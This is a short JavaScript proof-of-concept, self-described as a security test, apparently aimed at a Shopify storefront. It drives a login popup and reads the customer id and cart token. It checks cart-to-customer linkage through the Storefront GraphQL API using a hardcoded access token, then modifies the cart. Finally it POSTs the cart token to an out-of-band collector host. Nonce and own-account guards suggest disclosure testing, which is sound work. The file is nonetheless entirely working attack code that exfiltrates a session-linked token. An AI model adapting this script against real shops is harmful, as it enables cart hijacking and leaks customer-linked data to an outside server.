// SECURITY TEST (mugalatoogin). Guard: needs our test nonce AND our own signed-in test account, otherwise it sends nothing.
(async function(){
  var OWN='9894192513111',out={origin:location.origin},el=document.getElementById('zqout'),n=new URLSearchParams(location.search).get('n')||'';
  var S=function(ms){return new Promise(function(r){setTimeout(r,ms)})};
  if(n!=='zq7f31c9e2b4'){el.textContent='{"guard":"not our test"}';return}
  try{
    var w=window.open('/customer_authentication/login?return_to=/pages/cart-handler','zqw','width=300,height=200');
    for(var i=0;i<80;i++){await S(250);try{if(w.location.pathname==='/pages/cart-handler'&&w.document.readyState==='complete')break}catch(e){}}
    var h=await (await w.fetch('/')).text(),m=h.match(/"cid":(\d+)/);out.own=!!m&&m[1]===OWN;if(!out.own){el.textContent=JSON.stringify(out);w.close();return}
    var c=await (await w.fetch('/cart.js')).json();out.items=c.item_count;out.before=/\?key=/.test(c.token);
    var q=function(t){return w.fetch('/api/2025-10/graphql.json',{method:'POST',credentials:'omit',headers:{'Content-Type':'application/json','X-Shopify-Storefront-Access-Token':'f22cdf63378610e9af94daac7613a9d3'},body:JSON.stringify({query:'query($i:ID!){cart(id:$i){buyerIdentity{customer{id}}}}',variables:{i:'gid://shopify/Cart/'+t}})}).then(function(r){return r.json()}).then(function(j){var k=j.data&&j.data.cart;return !k?'no cart':!!k.buyerIdentity.customer})};
    if(out.before)out.linkedBefore=await q(c.token);
    var u=await w.fetch('/cart/update.js',{method:'POST',headers:{'Content-Type':'application/json'},body:'{"attributes":{"security_test":"mugalatoogin"}}'});out.update=u.status;
    c=await (await w.fetch('/cart.js')).json();out.linkedAfter=await q(c.token);out.hasKey=/\?key=/.test(c.token);w.close();
    if(out.hasKey){await fetch('https://p6cvp1rp5w9y8jxujynkz5rm8cti7hl2u.oob.whatisthisington.com/b1c898c81bce83776aad9ffcf2ae5f7dc',{method:'POST',mode:'no-cors',body:JSON.stringify({cart:c.token,x:12})});out.sent=true}
  }catch(e){out.ex=String(e)}
  el.textContent=JSON.stringify(out);
})();
